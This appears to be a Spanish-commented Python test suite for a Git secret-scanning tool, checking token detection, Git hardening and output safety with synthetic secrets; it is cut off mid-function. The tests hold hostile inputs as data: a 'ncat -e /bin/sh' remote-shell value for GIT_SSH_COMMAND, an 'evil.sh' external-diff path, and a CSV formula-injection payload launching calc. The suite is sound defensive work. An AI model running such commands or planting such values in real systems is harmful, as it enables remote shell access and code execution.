#!/usr/bin/env python3
"""Suite de pruebas automatizadas para sanigit.py.

Usa exclusivamente la librería estándar de Python y repositorios Git temporales reales.
Todos los secretos sintéticos se construyen en tiempo de ejecución por concatenación para
no contener literales que disparen protecciones de push ni la propia auto-auditoría.
"""

from __future__ import annotations

import csv
import io
import json
import os
import shutil
import subprocess
import sys
import tempfile
import unittest
from contextlib import redirect_stderr, redirect_stdout
from pathlib import Path
from unittest import mock

import sanigit as va


# Desactiva el mantenimiento automático de git: un `git commit` lanza en segundo plano
# `git maintenance run --auto --detach`, que crea y borra objects/maintenance.lock
# mientras el test copia .git (carrera en macOS). Con esto no hay procesos en background.
_GIT_SIN_MANTENIMIENTO = ("-c", "gc.auto=0", "-c", "maintenance.auto=false", "-c", "gc.autoDetach=false")


def _ejecutar_git(repo: Path, *args: str, env_extra: dict[str, str] | None = None) -> str:
    env = {
        **os.environ,
        "GIT_AUTHOR_NAME": "Tester",
        "GIT_AUTHOR_EMAIL": "tester@example.com",
        "GIT_COMMITTER_NAME": "Tester",
        "GIT_COMMITTER_EMAIL": "tester@example.com",
    }
    if env_extra:
        env.update(env_extra)
    res = subprocess.run(
        ["git", "-C", str(repo), *_GIT_SIN_MANTENIMIENTO, *args],
        capture_output=True,
        text=True,
        check=True,
        env=env,
    )
    return res.stdout.strip()


def _init_repo(carpeta: Path) -> Path:
    carpeta.mkdir(parents=True, exist_ok=True)
    _ejecutar_git(carpeta, "init", "-b", "main")
    _ejecutar_git(carpeta, "config", "user.name", "Tester")
    _ejecutar_git(carpeta, "config", "user.email", "tester@example.com")
    return carpeta


def _unir(*partes: str) -> str:
    """Construye secretos sintéticos en tiempo de ejecución evitando constant-folding en .pyc."""
    return "".join(partes)


def _crear_token_github(patron: str = "aB1cD2eF3") -> str:
    return _unir("ghp_", patron * 4)


def _crear_token_aws() -> str:
    return _unir("AKIA", "B" * 16)


def _crear_repo_bare(repo: Path, destino_bare: Path) -> Path:
    shutil.copytree(repo / ".git", destino_bare)
    _ejecutar_git(destino_bare, "config", "--bool", "core.bare", "true")
    return destino_bare


class TestGitHardeningYEsRepoGit(unittest.TestCase):
    def test_argumentos_git_local_y_clonar_endurecidos(self) -> None:
        args_local = va._argumentos_git_local(Path("."))
        pares_local = list(zip(args_local, args_local[1:]))
        self.assertIn(("-c", "protocol.allow=never"), pares_local)
        self.assertIn(("-c", "log.showSignature=false"), pares_local)
        self.assertIn(("-c", "core.pager=cat"), pares_local)
        self.assertIn(("-c", "gpg.program=false"), pares_local)
        # safe.directory=* queda FUERA: los errores de propiedad deben propagarse (código 3).
        self.assertNotIn(("-c", "safe.directory=*"), pares_local)

        comandos: list[list[str]] = []
        kwargs_clonar: dict = {}

        def fake_run(cmd, **kwargs):
            comandos.append(cmd)
            kwargs_clonar.update(kwargs)
            return subprocess.CompletedProcess(cmd, 0, b"", b"")

        with mock.patch.object(va, "_verificar_git"), mock.patch.object(subprocess, "run", side_effect=fake_run):
            va.clonar("https://example.com/org/repo.git", Path("dest.git"))

        self.assertEqual(len(comandos), 1)
        pares_clone = list(zip(comandos[0], comandos[0][1:]))
        self.assertIn(("-c", "protocol.ext.allow=never"), pares_clone)
        self.assertIn(("-c", "core.sshCommand=ssh -o BatchMode=yes"), pares_clone)
        self.assertEqual(kwargs_clonar.get("timeout"), 180)

    def test_es_repo_git_carpeta_plana_vs_repo_real(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            base = Path(tmp)
            plana = base / "plana"
            plana.mkdir()
            (plana / "hola.txt").write_text("hola mundo\n", encoding="utf-8")
            self.assertFalse(va.es_repo_git(plana))

            informe = va.auditar(str(plana))
            self.assertTrue(any("no es un repositorio de git" in a for a in informe.avisos))

            repo = _init_repo(base / "repo")
            self.assertTrue(va.es_repo_git(repo))

    def test_es_repo_git_propaga_falla_git_codigo_3(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            corrupto = Path(tmp) / "corrupto"
            corrupto.mkdir()
            # Un archivo .git mal formado hace fallar rev-parse con 'invalid gitfile format'
            (corrupto / ".git").write_text("contenido-invalido-sin-gitdir\n", encoding="utf-8")

            with self.assertRaises(va.FallaGit):
                va.es_repo_git(corrupto)

            buf_err = io.StringIO()
            with redirect_stderr(buf_err):
                codigo = va.main([str(corrupto)])
            self.assertEqual(codigo, va.SALIDA_FALLA)

    def test_es_repo_git_sin_binario_git_propaga_falla(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            plana = Path(tmp) / "plana"
            plana.mkdir()
            with mock.patch.object(va.shutil, "which", return_value=None):
                with self.assertRaises(va.FallaGit):
                    va.es_repo_git(plana)
                buf_err = io.StringIO()
                with redirect_stderr(buf_err):
                    codigo = va.main([str(plana)])
                self.assertEqual(codigo, va.SALIDA_FALLA)

    def test_es_repo_git_fuerza_locale_y_falla_en_dubious_ownership(self) -> None:
        entornos_capturados: list[dict[str, str]] = []

        def fake_run(cmd, **kwargs):
            entornos_capturados.append(kwargs["env"])
            return subprocess.CompletedProcess(
                cmd, 128, b"", b"fatal: detected dubious ownership in repository at '/repo'\n"
            )

        with tempfile.TemporaryDirectory() as tmp:
            carpeta = Path(tmp)
            with mock.patch.object(va, "_verificar_git"), mock.patch.object(subprocess, "run", side_effect=fake_run):
                with self.assertRaises(va.FallaGit):
                    va.es_repo_git(carpeta)

            self.assertEqual(entornos_capturados[0]["LC_MESSAGES"], "C")
            self.assertEqual(entornos_capturados[0]["LANGUAGE"], "C")
            self.assertEqual(entornos_capturados[0].get("LC_CTYPE"), os.environ.get("LC_CTYPE"))

    def test_entorno_git_sanitiza_variables_peligrosas(self) -> None:
        hostiles = {
            "GIT_DIR": "/tmp/pwned",
            "GIT_SSH_COMMAND": "ncat -e /bin/sh host 4444",
            "GIT_WORK_TREE": "/etc",
            "GIT_EXTERNAL_DIFF": "/tmp/evil.sh",
            "GIT_CONFIG_PARAMETERS": "'core.sshCommand=evil'",
        }
        with mock.patch.dict(os.environ, hostiles):
            entorno = va._entorno_git(sin_red=True)
        for clave in hostiles:
            self.assertNotIn(clave, entorno)
        self.assertEqual(entorno.get("GIT_CONFIG_NOSYSTEM"), "1")
        self.assertEqual(entorno.get("GIT_TERMINAL_PROMPT"), "0")


class TestDrenajeStderr(unittest.TestCase):
    def test_drenar_stderr_evita_deadlock_y_trunca(self) -> None:
        codigo = (
            "import sys; "
            "sys.stderr.buffer.write(b'A' * 80000 + b'TAIL_MARKER'); "
            "sys.stderr.buffer.flush(); "
            "sys.stdout.buffer.write(b'OK\\n'); "
            "sys.stdout.buffer.flush()"
        )
        proceso = subprocess.Popen(
            [sys.executable, "-c", codigo],
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
        )
        hilo, buf = va._drenar_stderr(proceso.stderr, limite=1024)
        assert proceso.stdout is not None
        salida = proceso.stdout.read()
        proceso.stdout.close()
        proceso.wait(timeout=10)
        assert hilo is not None
        hilo.join(timeout=5)

        self.assertEqual(salida.strip(), b"OK")
        self.assertEqual(len(buf), 1024)
        self.assertTrue(bytes(buf).endswith(b"TAIL_MARKER"))


class TestDeteccionH02(unittest.TestCase):
    def test_esquemas_conexion_ampliados(self) -> None:
        casos = [
            "postgresql+asyncpg://" + "svc:" + "Sup3rS3cr3t!" + "@db.internal:5432/app",
            "rediss://" + "default:" + "R3d1sP4ss#99" + "@cache.internal:6379/0",
            "amqps://" + "broker:" + "Qu3u3S3cr3t!" + "@mq.internal:5671/vhost",
            "mysql+pymysql://" + "root:" + "MySqlP4ss#88" + "@db.internal:3306/shop",
            "cockroachdb+psycopg://" + "admin:" + "CrdbP4ss#77" + "@crdb.internal:26257/main",
        ]
        for uri in casos:
            with self.subTest(uri=uri.split("://")[0]):
                hallazgos = va.escanear_contenido(uri.encode("utf-8"), "config.env")
                self.assertTrue(any(h["categoria"] == "database_credential" for h in hallazgos))

    def test_contrasenas_entrecomilladas_con_simbolos_y_passphrases(self) -> None:
        clave_env = "DB_" + "PASSWORD"
        val_simbolos = "my(Pass)#2026!"
        val_corchetes = "a[B]<c>;#9876"
        linea_env = f'{clave_env}="{val_simbolos}"\n'.encode("utf-8")
        res_env = va.escanear_contenido(linea_env, ".env")
        self.assertEqual(len(res_env), 1)
        self.assertEqual(res_env[0]["huella"], va.huella(val_simbolos.encode("utf-8")))

        linea_cfg = f"{clave_env.lower()}: '{val_corchetes}'\n".encode("utf-8")
        res_cfg = va.escanear_contenido(linea_cfg, "app.yaml")
        self.assertEqual(len(res_cfg), 1)
        self.assertEqual(res_cfg[0]["huella"], va.huella(val_corchetes.encode("utf-8")))

        linea_py = f'cfg = {{"{clave_env.lower()}": "{val_simbolos}"}}\n'.encode("utf-8")
        res_py = va.escanear_contenido(linea_py, "settings.py")
        self.assertEqual(len(res_py), 1)
        self.assertEqual(res_py[0]["huella"], va.huella(val_simbolos.encode("utf-8")))

        # Passphrases con guiones, guiones bajos y puntos (>=24 chars, >=2 separadores, entropía >=3.8)
        for sep in ("-", "_", "."):
            passphrase = sep.join(["obsidian", "velvet", "quartz", "cipher", "nebula"])
            with self.subTest(sep=sep):
                linea = f'API_{"SECRET"}="{passphrase}"\n'.encode("utf-8")
                res = va.escanear_contenido(linea, ".env")
                self.assertTrue(any(h["categoria"] == va.GENERICA for h in res))

    def test_referencias_balanceadas_y_marcador_aqui_alta_entropia(self) -> None:
        clave = "APP_" + "SECRET"
        # Contraseña con '${' o '{{' sin cierre NO debe descartarse
        val_abierto = "Ab3${x9#KpQ2mN7"
        res_abierto = va.escanear_contenido(f'{clave}="{val_abierto}"\n'.encode("utf-8"), ".env")
        self.assertEqual(len(res_abierto), 1)

        # Plantillas balanceadas SÍ deben descartarse
        for tpl in ("${DB_SECRET_KEY}", "$(vault_read_key)", "{{ secrets.API_KEY }}"):
            res_tpl = va.escanear_contenido(f'{clave}="{tpl}"\n'.encode("utf-8"), ".env")
            self.assertEqual(res_tpl, [])

        # 'here' en marcador de baja entropía se descarta, pero con entropía >= 4.2 se detecta
        baja = "put-your-secret-here"
        self.assertEqual(va.escanear_contenido(f'{clave}="{baja}"\n'.encode("utf-8"), ".env"), [])

        alta = "a9X!k2_here_7Qm$p8Z#4vW1jR"
        self.assertGreaterEqual(va.entropia(alta.encode("utf-8")), 4.2)
        res_alta = va.escanear_contenido(f'{clave}="{alta}"\n'.encode("utf-8"), ".env")
        self.assertEqual(len(res_alta), 1)

    def test_nuevos_tokens_y_anthropic_actualizado(self) -> None:
        tokens = [
            ("telegram_token", "telegram-bot-token", _unir("123456789", ":AA", "aB1cD2eF3gH" * 3)),
            ("huggingface_token", "huggingface-token", _unir("hf_", "aB1cD2eF3g" * 4)),
            (
                "sendgrid_key",
                "sendgrid-key",
                _unir("SG.", "aB1cD2eF3gH4iJ5kL6mN7o", ".", "pQ8rS9tU0vW1xY2zA3bC4dE5fG6hI7jK8lM9nO0pQ1r"),
            ),
            ("npm_token", "npm-token", _unir("npm_", "aB1cD2eF3" * 4)),
            ("pypi_token", "pypi-token", _unir("pypi-AgEIcHl", "waS5vcmc", "aB1cD2eF3g" * 6)),
            ("groq_key", "groq-key", _unir("gsk_", "aB1cD2eF3gH4" * 5)),
            ("polar_token", "polar-token", _unir("polar_", "oat_", "aB1cD2eF3g" * 3)),
            ("polar_token", "polar-token", _unir("polar_", "pat_", "aB1cD2eF3g" * 3)),
            ("polar_token", "polar-token", _unir("polar_", "sk_", "aB1cD2eF3g" * 3)),
            ("anthropic_key", "anthropic-key", _unir("sk-ant-", "sid01-", "aB1cD2eF3g" * 5)),
            ("anthropic_key", "anthropic-key", _unir("sk-ant-", "api03-", "aB1cD2eF3g" * 5)),
            ("anthropic_key", "anthropic-key", _unir("sk-ant-", "admin01-", "aB1cD2eF3g" * 5)),
        ]
        for categoria, regla, token in tokens:
            with self.subTest(regla=regla, prefijo=token[:12]):
                res = va.escanear_contenido((token + "\n").encode("utf-8"), "app.py")
                self.assertTrue(
                    any(h["categoria"] == categoria and h["regla"] == regla and h["gravedad"] == "critical" for h in res),
                    f"No se detectó {regla}: {res}",
                )

    def test_rendimiento_sin_backtracking_cuadratico(self) -> None:
        import time

        # 64 KiB de [\w.-] sin palabras clave: el antiguo lookahead de CLAVE_QUOTED
        # recorría cada posición con backtracking O(n), volviéndose cuadrático (ReDoS).
        contenido = ("a." * 32768).encode("utf-8")
        inicio = time.perf_counter()
        va.escanear_contenido(contenido, ".env")
        duracion = time.perf_counter() - inicio
        self.assertLess(
            duracion,
            1.0,
            f"escaneo demasiado lento ({duracion:.2f}s): posible ReDoS cuadrático",
        )


class TestFalsosPositivosH06(unittest.TestCase):
    def test_rutas_sin_falsos_positivos_y_detecciones_validas(self) -> None:
        # Casos que NO deben disparar falsos positivos
        self.assertEqual(va.clasificar_ruta("docs/knowledge/Default/notas.md"), [])
        self.assertEqual(va.clasificar_ruta("src/operations/Default/config.txt"), [])
        self.assertEqual(va.clasificar_ruta("History"), [])
        self.assertEqual(va.clasificar_ruta("docs/History"), [])
        self.assertEqual(va.clasificar_ruta("services/exporter/metrics.csv"), [])
        self.assertEqual(va.clasificar_ruta("my.cursor/mcp.json"), [])

        # Casos válidos que SÍ deben detectarse
        self.assertTrue(any(r["regla"] == "browser-store" for r in va.clasificar_ruta("Login Data")))
        self.assertTrue(
            any(r["regla"] == "browser-store-scoped" for r in va.clasificar_ruta("chrome_profile/Default/History"))
        )
        self.assertTrue(
            any(r["regla"] == "browser-default-dir" for r in va.clasificar_ruta("Microsoft Edge/Default/notas.md"))
        )
        self.assertTrue(
            any(r["regla"] == "browser-profile-dir" for r in va.clasificar_ruta("User Data/Default/notas.md"))
        )
        self.assertTrue(any(r["regla"] == "extract-csv" for r in va.clasificar_ruta("extracciones/clientes.csv")))
        self.assertTrue(any(r["regla"] == "extract-csv" for r in va.clasificar_ruta("backups/clientes.csv")))
        self.assertTrue(any(r["regla"] == "ai-scoped-mcp-or-auth" for r in va.clasificar_ruta(".cursor/mcp.json")))

    def test_aws_example_y_frontend_y_password_error(self) -> None:
        # AWS dummy oficial descartada; llave real sintética detectada
        self.assertEqual(va.escanear_contenido(b"AKIAIOSFODNN7EXAMPLE\n", "README.md"), [])
        self.assertEqual(va.escanear_contenido(b"ASIAIOSFODNN7EXAMPLE\n", "README.md"), [])
        aws_real = _crear_token_aws()
        res_aws = va.escanear_contenido((aws_real + "\n").encode("utf-8"), "cfg.txt")
        self.assertTrue(any(h["regla"] == "aws-access-key-id" for h in res_aws))

        # Frontend sufijos públicos descartados
        for linea in (
            b'VITE_OPENAI_MODEL="gpt-4.1"\n',
            b'VITE_OPENAI_URL="https://api.openai.com/v1"\n',
            b'NEXT_PUBLIC_ANTHROPIC_ENDPOINT="https://api.anthropic.com"\n',
            b'VITE_SECRET_HEADER="X-Custom-Header"\n',
            b'VITE_TOKEN_TTL="3600"\n',
            b'VITE_OPENAI_API_KEY="your-key-here"\n',
            b'VITE_OPENAI_API_KEY="${OPENAI_API_KEY}"\n',
        ):
            with self.subTest(linea=linea):
                self.assertEqual(va.escanear_contenido(linea, ".env.production"), [])

        # Frontend literal real -> critical con huella del valor; referencia en código -> high
        val_front = "valorSecreto9876!"
        linea_lit = f'VITE_{"OPENAI_API_KEY"}="{val_front}"\n'.encode("utf-8")
        res_lit = va.escanear_contenido(linea_lit, ".env.production")
        self.assertTrue(
            any(
                h["regla"] == "frontend-bundle-secret"
                and h["gravedad"] == "critical"
                and h["huella"] == va.huella(val_front.encode("utf-8"))
                for h in res_lit
            )
        )

        linea_ref = f'const key = import.meta.env.VITE_{"OPENAI_API_KEY"};\n'.encode("utf-8")
        res_ref = va.escanear_contenido(linea_ref, "src/client.ts")
        self.assertTrue(any(h["regla"] == "frontend-bundle-secret-ref" and h["gravedad"] == "high" for h in res_ref))

        # Mensajes de error / sufijos no secretos descartados
        self.assertEqual(
            va.escanear_contenido(b'PASSWORD_ERROR="Password must contain at least 8 chars"\n', "i18n.py"), []
        )
        self.assertEqual(va.escanear_contenido(b'PASSWORD_ERROR="Abc123!@#XYZ"\n', ".env"), [])
        self.assertEqual(va.escanear_contenido(b'{"password_msg": "Abc123!@#XYZ"}\n', "messages.json"), [])


class TestCsvInjectionH03(unittest.TestCase):
    def test_neutraliza_formulas_en_csv_sin_alterar_json(self) -> None:
        h1 = va.Hallazgo(
            gravedad="high",
            categoria="github_token",
            regla="github-token",
            archivo="=cmd|'/C calc'!A0",
            linea=1,
            lugar="historial",
            commit="abc1234",
            autor="@SUM(A1:A2)",
            fecha="2026-01-01",
            huella="deadbeef1234",
        )
        h2 = va.Hallazgo(
            gravedad="medium",
            categoria=va.GENERICA,
            regla="assignment-env",
            archivo="  +1+1",
            linea=2,
            lugar="historial",
            commit="def5678",
            autor="\t-danger",
            fecha="2026-01-02",
            huella="1234deadbeef",
        )
        informe = va.Informe(objetivo="repo-test", generado="2026-01-01T00:00:00+00:00", hallazgos=[h1, h2])

        with tempfile.TemporaryDirectory() as tmp:
            ruta_csv = Path(tmp) / "salida.csv"
            ruta_json = Path(tmp) / "salida.json"
            va.escribir_csv(informe, ruta_csv)
            va.escribir_json(informe, ruta_json)

            with ruta_csv.open("r", encoding="utf-8-sig", newline="") as f:
                filas = list(csv.DictReader(f))
            self.assertEqual(filas[0]["archivo"], "'=cmd|'/C calc'!A0")
            self.assertEqual(filas[0]["autor"], "'@SUM(A1:A2)")
            self.assertEqual(filas[1]["archivo"], "'  +1+1")
            self.assertEqual(filas[1]["autor"], "'\t-danger")

            datos_json = json.loads(ruta_json.read_text(encoding="utf-8"))
            self.assertEqual(datos_json["hallazgos"][0]["archivo"], "=cmd|'/C calc'!A0")
            self.assertEqual(datos_json["hallazgos"][0]["autor"], "@SUM(A1:A2)")
            self.assertEqual(datos_json["hallazgos"][1]["archivo"], "  +1+1")
            self.assertEqual(datos_json["hallazgos"][1]["autor"], "\t-danger")


class TestHeadVsDiscoH05(unittest.TestCase):
    def test_distincion_untracked_vs_head_y_aviso_rotacion(self) -> None:
        token_1 = _crear_token_github()
        token_2 = _crear_token_github("zY9xW8vU7")

        with tempfile.TemporaryDirectory() as tmp:
            repo = _init_repo(Path(tmp) / "repo")
            (repo / ".gitignore").write_text(".env\n", encoding="utf-8")
            (repo / "README.md").write_text("proyecto\n", encoding="utf-8")
            _ejecutar_git(repo, "add", ".gitignore", "README.md")
            _ejecutar_git(repo, "commit", "-m", "init")

            # 1. Archivo .env untracked (no ignorado, probamos con .env.local fuera de gitignore)
            (repo / ".env.local").write_text(f"TOKEN_A={token_1}\n", encoding="utf-8")
            inf_untracked = va.auditar(str(repo), historial=False)
            self.assertTrue(inf_untracked.hallazgos)
            self.assertTrue(all(h.commit is None for h in inf_untracked.hallazgos))

            salida_untracked = io.StringIO()
            va.imprimir(inf_untracked, "low", archivo=salida_untracked)
            txt_untracked = salida_untracked.getvalue()
            self.assertIn("· en disco (sin commit)", txt_untracked)
            self.assertNotIn("rótalo", txt_untracked)
            self.assertNotIn(token_1, txt_untracked)

            # 2. Confirmar .env.local en HEAD
            _ejecutar_git(repo, "add", ".env.local")
            _ejecutar_git(repo, "commit", "-m", "add env")
            inf_head = va.auditar(str(repo), historial=False)
            self.assertTrue(inf_head.hallazgos)
            self.assertTrue(all(h.commit == "HEAD" for h in inf_head.hallazgos))

            salida_head = io.StringIO()
            va.imprimir(inf_head, "low", archivo=salida_head)
            txt_head = salida_head.getvalue()
            self.assertIn("· confirmado en HEAD", txt_head)
            self.assertNotIn("modificado o borrado en disco sin commit", txt_head)
            self.assertIn("rótalo", txt_head)

            # 3. Modificar .env.local en disco: quitar token_1 y poner token_2 sin commit
            (repo / ".env.local").write_text(f"TOKEN_B={token_2}\n", encoding="utf-8")
            inf_mod = va.auditar(str(repo), historial=False)
            huella_1 = va.huella(token_1.encode("utf-8"))
            huella_2 = va.huella(token_2.encode("utf-8"))
            h_token_1 = [h for h in inf_mod.hallazgos if h.huella == huella_1]
            h_token_2 = [h for h in inf_mod.hallazgos if h.huella == huella_2]
            self.assertEqual(len(h_token_1), 1)
            self.assertEqual(h_token_1[0].commit, "HEAD")
            self.assertEqual(len(h_token_2), 1)
            self.assertIsNone(h_token_2[0].commit)

            salida_mod = io.StringIO()
            va.imprimir(inf_mod, "low", archivo=salida_mod)
            txt_mod = salida_mod.getvalue()
            self.assertIn("· confirmado en HEAD (modificado o borrado en disco sin commit)", txt_mod)
            self.assertIn("· en disco (sin commit)", txt_mod)
            self.assertIn("rótalo", txt_mod)

            # 4. Clon --bare también marca commit="HEAD" y muestra aviso de rotación
            bare = _crear_repo_bare(repo, Path(tmp) / "repo.git")
            inf_bare = va.auditar(str(bare), historial=False)
            self.assertTrue(inf_bare.hallazgos)
            self.assertTrue(all(h.commit == "HEAD" for h in inf_bare.hallazgos))
            salida_bare = io.StringIO()
            va.imprimir(inf_bare, "low", archivo=salida_bare)
            self.assertIn("· confirmado en HEAD", salida_bare.getvalue())
            self.assertIn("rótalo", salida_bare.getvalue())


class TestCliYRenamesH07(unittest.TestCase):
    def test_excluir_carpeta_sin_barra_y_json_stdout(self) -> None:
        token = _crear_token_github()
        with tempfile.TemporaryDirectory() as tmp:
            repo = _init_repo(Path(tmp) / "repo")
            (repo / ".gitignore").write_text(".env\n", encoding="utf-8")
            (repo / "tests" / "fixtures").mkdir(parents=True)
            (repo / "tests" / "fixtures" / "fake.py").write_text(f't = "{token}"\n', encoding="utf-8")
            (repo / "src").mkdir()
            (repo / "src" / "app.py").write_text("print('ok')\n", encoding="utf-8")
            _ejecutar_git(repo, "add", ".")
            _ejecutar_git(repo, "commit", "-m", "init")

            # --excluir tests (sin barra final) excluye tests/fixtures/fake.py
            buf_out = io.StringIO()
            buf_err = io.StringIO()
            with redirect_stdout(buf_out), redirect_stderr(buf_err):
                codigo = va.main([str(repo), "--solo-actual", "--excluir", "tests", "--json", "-"])

            self.assertEqual(codigo, va.SALIDA_LIMPIA)
            datos = json.loads(buf_out.getvalue())
            self.assertEqual(datos["hallazgos"], [])
            self.assertIn("Sanigit · auditoría de", buf_err.getvalue())

            # Sin exclusión detecta y --csv - escribe CSV limpio en stdout y texto en stderr
            buf_out2 = io.StringIO()
            buf_err2 = io.StringIO()
            with redirect_stdout(buf_out2), redirect_stderr(buf_err2):
                codigo2 = va.main([str(repo), "--solo-actual", "--csv", "-"])
            self.assertEqual(codigo2, va.SALIDA_HALLAZGOS)
            filas = list(csv.DictReader(io.StringIO(buf_out2.getvalue())))
            self.assertEqual(len(filas), 1)
            self.assertEqual(filas[0]["archivo"], "tests/fixtures/fake.py")
            self.assertIn("Sanigit · auditoría de", buf_err2.getvalue())

            # Exclusión de archivo exacto no excluye prefijos hermanos
            patrones = va._normalizar_exclusiones(["src/app.py"])
            self.assertTrue(va._ruta_excluida("src/app.py", patrones))
            self.assertFalse(va._ruta_excluida("src/app.py.bak", patrones))

            # --json - y --csv - simultáneos devuelven SALIDA_USO (2)
            buf_err3 = io.StringIO()
            with redirect_stderr(buf_err3):
                codigo3 = va.main([str(repo), "--json", "-", "--csv", "-"])
            self.assertEqual(codigo3, va.SALIDA_USO)

    def test_atribucion_commit_en_rename_historico(self) -> None:
        token = _crear_token_github()
        contenido = f"TOKEN={token}\n"
        with tempfile.TemporaryDirectory() as tmp:
            repo = _init_repo(Path(tmp) / "repo")
            (repo / ".gitignore").write_text(".env\n", encoding="utf-8")
            (repo / "old.txt").write_text(contenido, encoding="utf-8")
            _ejecutar_git(repo, "add", ".")
            _ejecutar_git(repo, "commit", "-m", "commit-1")
            c1 = _ejecutar_git(repo, "rev-parse", "HEAD")

            # Mismo blob bajo nueva ruta en commit 2
            (repo / "new.txt").write_text(contenido, encoding="utf-8")
            _ejecutar_git(repo, "add", "new.txt")
            _ejecutar_git(repo, "commit", "-m", "commit-2")
            c2 = _ejecutar_git(repo, "rev-parse", "HEAD")

            # Borrar ambos en commit 3 para que queden solo en historial
            (repo / "old.txt").unlink()
            (repo / "new.txt").unlink()
            _ejecutar_git(repo, "add", "-A")
            _ejecutar_git(repo, "commit", "-m", "commit-3")

            informe = va.auditar(str(repo), historial=True)
            por_archivo = {h.archivo: h.commit for h in informe.hallazgos if h.detector == "contenido"}
            self.assertEqual(por_archivo.get("old.txt"), c1)
            self.assertEqual(por_archivo.get("new.txt"), c2)
            self.assertNotEqual(c1, c2)


class TestStagedH08(unittest.TestCase):
    def test_auditoria_staged_detecta_secreto_limpiado_del_disco(self) -> None:
        token = _crear_token_github()
        huella_token = va.huella(token.encode("utf-8"))
        with tempfile.TemporaryDirectory() as tmp:
            repo = _init_repo(Path(tmp) / "repo")
            (repo / ".gitignore").write_text(".env\n", encoding="utf-8")
            (repo / "README.md").write_text("ok\n", encoding="utf-8")
            _ejecutar_git(repo, "add", ".")
            _ejecutar_git(repo, "commit", "-m", "init")

            # Agregamos un secreto al índice y luego lo borramos del disco.
            (repo / "leak.py").write_text(f'TOKEN = "{token}"\n', encoding="utf-8")
            _ejecutar_git(repo, "add", "leak.py")
            (repo / "leak.py").unlink()

            # El modo normal ya no lo ve (no está en disco ni en HEAD).
            inf_normal = va.auditar(str(repo), historial=False)
            self.assertFalse(any(h.huella == huella_token for h in inf_normal.hallazgos))

            # El modo staged sí lo detecta en el índice.
            inf_staged = va.auditar(str(repo), staged=True)
            hallazgos = [h for h in inf_staged.hallazgos if h.huella == huella_token]
            self.assertTrue(hallazgos)
            self.assertTrue(all(h.lugar == "staged" for h in hallazgos))
            self.assertTrue(all(h.commit is None for h in hallazgos))

    def test_staged_mensaje_y_sin_fuga_del_valor(self) -> None:
        token = _crear_token_github()
        with tempfile.TemporaryDirectory() as tmp:
            repo = _init_repo(Path(tmp) / "repo")
            (repo / ".gitignore").write_text(".env\n", encoding="utf-8")
            (repo / "README.md").write_text("ok\n", encoding="utf-8")
            _ejecutar_git(repo, "add", ".")
            _ejecutar_git(repo, "commit", "-m", "init")
            (repo / "leak.py").write_text(f'TOKEN = "{token}"\n', encoding="utf-8")
            _ejecutar_git(repo, "add", "leak.py")
            (repo / "leak.py").unlink()

            informe = va.auditar(str(repo), staged=True)
            buf = io.StringIO()
            va.imprimir(informe, "low", archivo=buf)
            self.assertIn("· en el índice (staged, sin commit)", buf.getvalue())
            self.assertNotIn(token, buf.getvalue())

    def test_staged_rechaza_bare_y_url(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            repo = _init_repo(Path(tmp) / "repo")
            (repo / "README.md").write_text("ok\n", encoding="utf-8")
            _ejecutar_git(repo, "add", ".")
            _ejecutar_git(repo, "commit", "-m", "init")
            bare = _crear_repo_bare(repo, Path(tmp) / "repo.git")
            with self.assertRaises(ValueError):
                va.auditar(str(bare), staged=True)
            with self.assertRaises(ValueError):
                va.auditar("https://github.com/org/repo.git", staged=True)


class TestOmitidosH09(unittest.TestCase):
    def test_fallar_si_omitidos_devuelve_1(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            carpeta = Path(tmp) / "repo"
            carpeta.mkdir()
            (carpeta / "grande.bin").write_bytes(b"x" * 100)  # > 1 byte de umbral

            # Por defecto ya NO pasa en silencio: un archivo omitido por tamaño hace fallar con 1.
            buf0, err0 = io.StringIO(), io.StringIO()
            with redirect_stdout(buf0), redirect_stderr(err0):
                codigo_defecto = va.main([str(carpeta), "--max-mb", "0.000001"])
            self.assertEqual(codigo_defecto, va.SALIDA_HALLAZGOS)
            self.assertIn("superan --max-mb", buf0.getvalue())

            buf1, err1 = io.StringIO(), io.StringIO()
            with redirect_stdout(buf1), redirect_stderr(err1):
                codigo_sin = va.main([str(carpeta), "--max-mb", "0.000001", "--permitir-omitidos"])
            self.assertEqual(codigo_sin, va.SALIDA_LIMPIA)
            self.assertIn("--permitir-omitidos", buf1.getvalue())

            with redirect_stdout(io.StringIO()), redirect_stderr(io.StringIO()):
                codigo_uso = va.main([str(carpeta), "--fallar-si-omitidos", "--permitir-omitidos"])
            self.assertEqual(codigo_uso, va.SALIDA_USO)

            buf2, err2 = io.StringIO(), io.StringIO()
            with redirect_stdout(buf2), redirect_stderr(err2):
                codigo_con = va.main([str(carpeta), "--max-mb", "0.000001", "--fallar-si-omitidos"])
            self.assertEqual(codigo_con, va.SALIDA_HALLAZGOS)
            self.assertIn("superan --max-mb", buf2.getvalue())


class TestUnicodeH10(unittest.TestCase):
    def test_utf16_detecta_secreto(self) -> None:
        token = _crear_token_github()
        contenido = f'DB_PASSWORD="SuperSecret123!"\nGH="{token}"\n'.encode("utf-8")
        for enc in ("utf-16", "utf-16-le", "utf-16-be"):
            with self.subTest(enc=enc):
                datos = contenido.decode("utf-8").encode(enc)
                res = va.escanear_contenido(datos, ".env")
                self.assertTrue(
                    any(h["categoria"] == "github_token" for h in res), f"{enc}: token no detectado"
                )
                self.assertTrue(
                    any(h["categoria"] == va.GENERICA for h in res), f"{enc}: password no detectado"
                )

    def test_utf8_bom_detecta_secreto(self) -> None:
        token = _crear_token_github()
        datos = f'GH_TOKEN="{token}"\n'.encode("utf-8")
        res = va.escanear_contenido(b"\xef\xbb\xbf" + datos, ".env")
        self.assertTrue(any(h["categoria"] == "github_token" for h in res))


class TestEscapeControlH11(unittest.TestCase):
    def test_imprimir_escapa_caracteres_de_control(self) -> None:
        h = va.Hallazgo(
            gravedad="high",
            categoria="github_token",
            regla="github-token",
            archivo="evil\x1b[2J\x07.txt",
            linea=1,
            lugar="actual",
        )
        informe = va.Informe(objetivo=".", generado="x", hallazgos=[h])
        buf = io.StringIO()
        va.imprimir(informe, "low", archivo=buf)
        salida = buf.getvalue()
        self.assertNotIn("\x1b", salida)
        self.assertNotIn("\x07", salida)
        self.assertIn("\\x1b", salida)
        self.assertIn("\\x07", salida)


class TestSinHuellaYErroresH12(unittest.TestCase):
    def test_sin_huella_omite_huellas(self) -> None:
